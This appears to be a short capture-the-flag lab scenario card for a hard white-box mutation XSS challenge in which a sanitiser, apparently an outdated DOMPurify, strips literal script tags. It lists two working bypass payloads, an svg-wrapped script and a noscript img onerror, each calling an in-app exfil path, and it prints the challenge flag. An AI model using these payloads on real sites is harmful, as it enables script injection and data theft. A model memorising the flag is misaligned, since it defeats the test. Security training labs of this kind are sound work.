# Scenario 024 — Mutation XSS via DOMPurify version drift

**Port:** 8024 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** XSS-MX

Sanitiser strips `<script>` literally. Bypass with `<svg><script>fetch('/admin/exfil')</script></svg>` (no literal opening tag at top level) or use `<noscript><img src=x onerror=fetch('/admin/exfil')></noscript>`.

## Flag
`FLAG{fdce120ce3c8a94b44dad810c168bea9}`
